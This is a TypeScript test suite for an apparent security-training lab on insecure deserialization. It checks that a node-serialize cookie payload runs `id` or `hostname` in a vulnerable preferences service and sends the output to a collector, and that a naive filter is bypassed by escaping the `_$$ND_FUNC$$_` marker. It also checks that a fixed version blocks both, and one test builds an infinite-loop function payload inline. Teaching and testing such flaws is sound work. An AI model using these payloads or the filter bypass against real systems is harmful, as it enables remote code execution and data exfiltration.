// A08 insecure-deserialization: the portal keeps a customer's theme and language in `nordvik_prefs` (base64 of the
// JSON, F7) and has the preferences service (prefs, 10.68.0.21) read it on every page, the sign-in page included.
// Vulnerable reads it with node-serialize, so the lab payload (nodeser.py, R9) runs `id` or `hostname` in the service and
// sends the output once to the collector, whose Callbacks page shows it. Naive refuses the raw flag `_$$ND_FUNC$$_`
// (the cookie is reset, no callback), and the flag written `_$$ND_FUNC$$_` gets past it. Fixed parses JSON against
// an allowlist: neither payload runs, and a real high-contrast theme still shows. The service answers the portal alone, and a
// read that never ends is stopped at 3 s without harming it.
import { afterEach, before, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, a08Base, closeTraceCursors, collectorLog, compose, demoFences, getPage, inAttacker, requireServices, resetA08Portal, waitHealthy } from "./helpers.ts";
import { INSECURE_DESERIALIZATION, INSECURE_DESERIALIZATION_RUNS } from "./a08-payloads.ts";

const ID = "insecure-deserialization";
const LESSON = "A08/deserialization/node-serialize-cookie.md";
type Mode = "vulnerable" | "naive" | "fixed";
const MODES: Mode[] = ["vulnerable", "naive", "fixed"];
const COOKIE = "nordvik_prefs";
const login = (mode: Mode) => `http://10.68.0.12:3000/v/${ID}/${mode}/login`;
const payloadCurl = (mode: Mode, escape = false, command = "id") =>
  `curl -s -o /dev/null -w '%{http_code}\\n' -b "${COOKIE}=$(/opt/tools/nodeser.py ${mode} ${command}${escape ? " --escape" : ""} --cookie)" ${login(mode)}`;
const setCookieLine = (mode: Mode, value: string) => `${COOKIE}=${value}; Path=/v/${ID}/${mode}/; HttpOnly; SameSite=Lax`;
const b64 = (s: string) => Buffer.from(s, "utf8").toString("base64");

before(() => requireServices(["prefs"]));
beforeEach(resetA08Portal);
afterEach(closeTraceCursors);

/** The attacker's lines; fails the test on a non-zero exit. */
async function attacker(...lines: string[]): Promise<string> {
  const r = await inAttacker(lines, 20_000);
  assert.equal(r.code, 0, r.stderr);
  return r.stdout;
}

/** The decoded outputs of the collector's /oob/<mode>/ callbacks, each with the address it came from. */
async function callbacks(mode: Mode): Promise<{ output: string; from: string }[]> {
  const prefix = INSECURE_DESERIALIZATION.callback(mode);
  return (await collectorLog())
    .split("\n")
    .map((l) => / GET (\/oob\/\S*) from=(\S+) /.exec(l))
    .filter((m): m is RegExpExecArray => m !== null && m[1]!.startsWith(prefix))
    .map((m) => ({ output: decodeURIComponent(m[1]!.slice(prefix.length)), from: m[2]! }));
}

/** What `command` prints inside the preferences service. */
async function inPrefs(command: string): Promise<string> {
  const r = await compose("exec", "-T", "prefs", command);
  assert.equal(r.code, 0, r.stderr);
  return r.stdout.trim();
}

test("the lesson's fences are the brief's: 13 in all, the Callbacks page four times, nothing typed in the Victim pane", async () => {
  assert.deepEqual(await demoFences(LESSON), [
    `curl -sI ${login("vulnerable")}`,
    `echo ${INSECURE_DESERIALIZATION.defaultCookie} | base64 -d`,
    "/opt/tools/nodeser.py vulnerable id",
    payloadCurl("vulnerable"),
    payloadCurl("naive"),
    "/opt/tools/nodeser.py naive id --escape",
    payloadCurl("naive", true),
    payloadCurl("fixed"),
    payloadCurl("fixed", true),
  ]);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), Array(4).fill("loot/oob"));
  assert.deepEqual(await demoFences(LESSON, "victim"), []);
});

test("before any sign-in, the sign-in page sets the default cookie on the mode's path, and base64 -d reads it back", async () => {
  for (const mode of MODES) {
    const out = await attacker(`curl -sI ${login(mode)}`);
    assert.match(out, /^HTTP\/1\.1 200 OK\r?$/m, mode);
    const lines = out.split(/\r?\n/).filter((l) => /^set-cookie:/i.test(l));
    assert.deepEqual(lines.map((l) => l.replace(/^set-cookie: /i, "")), [setCookieLine(mode, INSECURE_DESERIALIZATION.defaultCookie)], mode);
  }
  assert.equal(await attacker(`echo ${INSECURE_DESERIALIZATION.defaultCookie} | base64 -d`), '{"theme":"light","lang":"sv"}');
});

test("Vulnerable: the payload's sign-in page answers 200, and the one callback, from the preferences service, is exactly `id`'s output there; `hostname` gives prefs", async () => {
  assert.equal(await attacker(payloadCurl("vulnerable")), "200\n");
  const id = await inPrefs("id");
  assert.match(id, /^uid=1000\(node\) gid=1000\(node\)/);
  assert.deepEqual(await callbacks("vulnerable"), [{ output: id, from: INSECURE_DESERIALIZATION.from }]);
  assert.equal(await attacker(payloadCurl("vulnerable", false, "hostname")), "200\n");
  assert.deepEqual((await callbacks("vulnerable")).map((c) => c.output), [id, "prefs"]);
  assert.equal(await inPrefs("hostname"), "prefs");
  // The Callbacks page the lesson opens shows it.
  const page = await getPage(`${ORIGINS.collector}/loot/oob/vulnerable`);
  assert.equal(page.status, 200);
  assert.match(page.text, /<h1>Callbacks · vulnerable<\/h1>/);
  assert.ok(page.text.includes("/oob/vulnerable/uid=1000(node)"), page.text);
});

test("the payload's own page is an ordinary sign-in page with a theme: the function returned `light`", async () => {
  const cookie = (await attacker("/opt/tools/nodeser.py vulnerable id --cookie")).trim();
  const r = await getPage(`${a08Base(ID, "vulnerable")}login`, `${COOKIE}=${cookie}`);
  assert.equal(r.status, 200);
  assert.match(r.text, /<h1>Sign in to the customer portal<\/h1>/);
  assert.deepEqual(r.setCookies, [], "the cookie was read, not refused");
});

test("Naive: the plain payload is refused (no callback, the cookie reset to the default); the escaped one lands", async () => {
  assert.equal(await attacker(payloadCurl("naive")), "200\n");
  assert.deepEqual(await callbacks("naive"), []);
  const plain = (await attacker("/opt/tools/nodeser.py naive id --cookie")).trim();
  const refused = await getPage(`${a08Base(ID, "naive")}login`, `${COOKIE}=${plain}`);
  assert.deepEqual(refused.setCookies, [setCookieLine("naive", INSECURE_DESERIALIZATION.defaultCookie)]);
  assert.deepEqual(await callbacks("naive"), [], "refused again, still nothing");
  const escaped = await attacker("/opt/tools/nodeser.py naive id --escape");
  assert.ok(escaped.includes("\\u005f$$ND_FUNC$$_") && !escaped.includes('"_$$ND_FUNC$$_'), escaped);
  assert.equal(await attacker(payloadCurl("naive", true)), "200\n");
  assert.deepEqual(await callbacks("naive"), [{ output: await inPrefs("id"), from: INSECURE_DESERIALIZATION.from }]);
});

test("Fixed: neither payload runs, both cookies are reset, and a real high-contrast theme (or one key of it) still shows", async () => {
  for (const escape of [false, true]) {
    assert.equal(await attacker(payloadCurl("fixed", escape)), "200\n");
    const cookie = (await attacker(`/opt/tools/nodeser.py fixed id${escape ? " --escape" : ""} --cookie`)).trim();
    const r = await getPage(`${a08Base(ID, "fixed")}login`, `${COOKIE}=${cookie}`);
    assert.deepEqual(r.setCookies, [setCookieLine("fixed", INSECURE_DESERIALIZATION.defaultCookie)], `escape ${escape}`);
    assert.doesNotMatch(r.text, /theme-contrast/);
  }
  assert.deepEqual(await callbacks("fixed"), []);
  for (const value of [INSECURE_DESERIALIZATION.contrastCookie, b64('{"theme":"contrast"}')]) {
    const r = await getPage(`${a08Base(ID, "fixed")}login`, `${COOKIE}=${value}`);
    assert.equal(r.status, 200);
    assert.match(r.text, /<html lang="en" class="theme-contrast"/, value);
    assert.doesNotMatch(r.text, /data-theme/, "targets are light only");
    assert.deepEqual(r.setCookies, [], "a real preference is kept");
  }
});

test("the payload table is what each mode does: a callback exactly where it says, for the plain and the escaped payload", async () => {
  for (const mode of MODES) {
    for (const escape of [false, true]) {
      await resetA08Portal();
      assert.equal(await attacker(payloadCurl(mode, escape)), "200\n");
      const runs = escape ? INSECURE_DESERIALIZATION_RUNS[mode].escaped : INSECURE_DESERIALIZATION_RUNS[mode].plain;
      assert.equal((await callbacks(mode)).length, runs ? 1 : 0, `${mode}, escape ${escape}`);
    }
  }
});

test("every mode shows the high-contrast theme for a real preference, and it stays light", async () => {
  for (const mode of MODES) {
    const r = await getPage(`${a08Base(ID, mode)}login`, `${COOKIE}=${INSECURE_DESERIALIZATION.contrastCookie}`);
    assert.match(r.text, /class="theme-contrast"/, mode);
    assert.doesNotMatch(r.text, /data-theme|color-scheme: dark/, mode);
  }
});

test("/read/<mode> answers the portal only: the attacker and the presenter get 403, /healthz answers anyone on nordvik", async () => {
  const fromAttacker = await attacker(
    "curl -s -o /dev/null -w '%{http_code}\\n' -X POST -H 'content-type: text/plain' --data '{}' http://10.68.0.21:4300/read/vulnerable",
    "curl -s http://10.68.0.21:4300/healthz",
  );
  assert.equal(fromAttacker, "403\nok\n");
  const fromPresenter = await compose(
    "exec",
    "-T",
    "presenter",
    "node",
    "-e",
    "fetch('http://10.68.0.21:4300/read/vulnerable',{method:'POST',headers:{'content-type':'text/plain'},body:'{}'}).then(r=>console.log(r.status),e=>console.log('FAILED '+e.message))",
  );
  assert.equal(fromPresenter.stdout.trim(), "403", fromPresenter.stderr);
});

test("a payload that never returns (`while(true){}`) is stopped at 3 s: the page still answers, the cookie is reset, and prefs stays healthy", { timeout: 60_000 }, async () => {
  const loop = b64(JSON.stringify({ theme: "_$$ND_FUNC$$_function(){while(true){}}()", lang: "sv" }));
  const started = Date.now();
  const r = await fetch(`${a08Base(ID, "vulnerable")}login`, { headers: { cookie: `${COOKIE}=${loop}` }, redirect: "manual", signal: AbortSignal.timeout(30_000) });
  const took = Date.now() - started;
  assert.equal(r.status, 200);
  assert.deepEqual(r.headers.getSetCookie(), [setCookieLine("vulnerable", INSECURE_DESERIALIZATION.defaultCookie)], "a read that was stopped is a refusal");
  assert.ok(took >= 2_900 && took < 8_000, `stopped at the read's 3 s bound (${took} ms)`);
  await waitHealthy("prefs", 15_000);
  const ok = await getPage(`${a08Base(ID, "vulnerable")}login`, `${COOKIE}=${INSECURE_DESERIALIZATION.contrastCookie}`);
  assert.match(ok.text, /class="theme-contrast"/, "the next read works");
});
